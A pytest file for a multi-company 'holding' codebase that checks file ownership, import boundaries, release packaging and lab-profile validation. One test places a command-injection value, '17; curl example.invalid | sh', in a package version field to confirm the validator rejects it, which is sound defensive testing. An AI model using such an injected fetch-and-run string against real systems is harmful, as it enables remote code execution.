"""Contracts and behavioral compatibility of the holding."""
import hashlib
import importlib
import inspect
import json
from pathlib import Path
import subprocess
import sys
import zipfile
import pytest
from holding.layout import ROOT,COMPANIES,implementation,logical_path,layout
from holding.registry import inspect as inventory,owner
from holding.boundaries import check
from holding.package import package


def test_registered_companies_and_complete_ownership():
    report=inventory()
    assert [company['id'] for company in report['companies']]==list(COMPANIES)
    assert report['status']=='passed' and not report['unassigned_files']
    assert owner('tools/saas/service.py')=='platform'
    assert owner('lab/manage.py')=='labs'
    assert owner('modules/module_02/inventory.py')=='audit'
    assert owner('modules/module_08/crypto/verifier.py')=='commerce'
    with pytest.raises(ValueError):owner('unknown-root-company/new.py')


def test_library_ports_do_not_give_unreviewed_private_access():
    assert check()['status']=='passed'
    assert not check()['private_cross_company_imports']


def test_company_api_reuses_same_saas_type_and_existing_private_storage(tmp_path):
    from companies.platform import accounts
    from tools.saas import SaaS
    service=accounts(tmp_path/'state')
    assert type(service) is SaaS
    source=Path(inspect.getsourcefile(SaaS.bootstrap))
    assert source.is_relative_to(ROOT/'companies/platform')
    assert Path(importlib.import_module('tools.saas.service').__file__)==ROOT/'tools/saas/service.py'
    service.bootstrap('owner','only-a-synthetic-company-password')
    token=service.auth.login('owner','only-a-synthetic-company-password')
    assert service.whoami(token)['role']=='platform_admin'


def test_relocation_map_has_one_authoritative_regular_source_per_alias():
    data=layout();assert len(data['redirects'])==len(set(data['redirects'].values()))
    for old,new in data['redirects'].items():
        assert implementation(old)==ROOT/new
        assert logical_path(new)==old
        assert not (ROOT/new).is_symlink()
        assert '_load(globals())' in (ROOT/old).read_text()


def test_inventory_works_in_installed_release_without_git(tmp_path,monkeypatch):
    from holding.registry import source_files
    root=tmp_path/'release/src';root.mkdir(parents=True)
    (root/'guardian-holding.py').write_text('example')
    metadata=dict(manifest=dict(files={'guardian-holding.py':'example-hash'}))
    (root.parent/'release.json').write_text(json.dumps(metadata))
    monkeypatch.setattr(subprocess,'check_output',lambda *a,**kw:pytest.fail('Installed discovery must not require Git'))
    assert source_files(root)==['guardian-holding.py']
    metadata['manifest']['files']['../outside']='invalid'
    (root.parent/'release.json').write_text(json.dumps(metadata))
    with pytest.raises(ValueError):source_files(root)


def test_protected_installers_crypto_and_guest_sources_unchanged():
    sealed=json.loads((ROOT/'holding/sealed-capsules.json').read_text())['files']
    for name,digest in sealed.items():assert hashlib.sha256((ROOT/name).read_bytes()).hexdigest()==digest,name
    script=(ROOT/'hardening/install.sh').read_text()
    import re
    names=re.search('for module in (.*?); do',script).group(1).split()
    for name in names:assert 'tools/'+name+'.py' in sealed


def test_labs_constructor_never_starts_a_vm(tmp_path,monkeypatch):
    from companies.labs import laboratory
    path=tmp_path/'lab.json';path.write_text(json.dumps(dict(vms=[])))
    monkeypatch.setattr(subprocess,'run',lambda *a,**k:pytest.fail('No execution while opening a lab manifest'))
    lab=laboratory(path)
    assert lab.config['vms']==[]


def test_commerce_and_audit_fail_closed_without_changing_system():
    from companies.commerce import verify_license
    from modules.module_08.crypto.verifier import LicenseStatus
    from companies.audit import verify_control_receipt
    assert verify_license(b'{}',{}).status is LicenseStatus.INVALID_FORMAT
    with pytest.raises(KeyError):
        verify_control_receipt({}, {}, {}, {})


def profile():
    return dict(schema='sg.lab.profile.v1',os=dict(id='debian',version='13',architecture='amd64',kernel='6.12.118'),role='application',packages=[dict(name='postgresql',version='17.12')],services=[dict(name='postgresql.service',expected_state='active')])


@pytest.mark.parametrize('secret_field',['password','token','private_key','environment','database_dump','instructions'])
def test_lab_profile_rejects_secrets_and_unrecognized_fields(secret_field):
    from companies.labs.profiles import validate_profile
    document=profile();document[secret_field]='not-allowed'
    with pytest.raises(ValueError):validate_profile(document)


def test_profile_is_only_representative_not_a_verified_clone():
    from companies.labs.profiles import validate_profile
    result=validate_profile(profile())
    assert result['assurance']=='representative_only' and result['provenance']=='client_declared'
    bad=profile();bad['packages'][0]['version']='17; curl example.invalid | sh'
    with pytest.raises(ValueError):validate_profile(bad)


def test_worktree_package_contains_authoritative_sources_without_git_mutation(tmp_path):
    git_checkout=(ROOT/'.git').exists()
    before=subprocess.check_output(['git','rev-parse','HEAD'],cwd=ROOT) if git_checkout else (ROOT/'release-manifest.json').read_bytes()
    staged=subprocess.check_output(['git','diff','--cached','--name-only'],cwd=ROOT) if git_checkout else None
    target=tmp_path/'source.zip';result=package(ROOT,target)
    with zipfile.ZipFile(target) as archive:
        data=json.loads(archive.read('server-guardian/release-manifest.json'))
        assert data['worktree'] is True
        for name in ['tools/saas/service.py',layout()['redirects']['tools/saas/service.py'],'holding/legacy-map.json']:
            assert hashlib.sha256(archive.read('server-guardian/'+name)).hexdigest()==data['files'][name]
    if git_checkout:
        assert subprocess.check_output(['git','rev-parse','HEAD'],cwd=ROOT)==before
        assert subprocess.check_output(['git','diff','--cached','--name-only'],cwd=ROOT)==staged
    else:
        assert (ROOT/'release-manifest.json').read_bytes()==before
        assert not (ROOT/'.git').exists()
    assert result['git_mutations'] is False


@pytest.mark.parametrize('company',COMPANIES)
def test_company_has_independent_discovery_command(company):
    result=subprocess.run([sys.executable,'-m','companies.'+company,'about'],cwd=ROOT,capture_output=True,text=True,check=True)
    assert json.loads(result.stdout)['id']==company
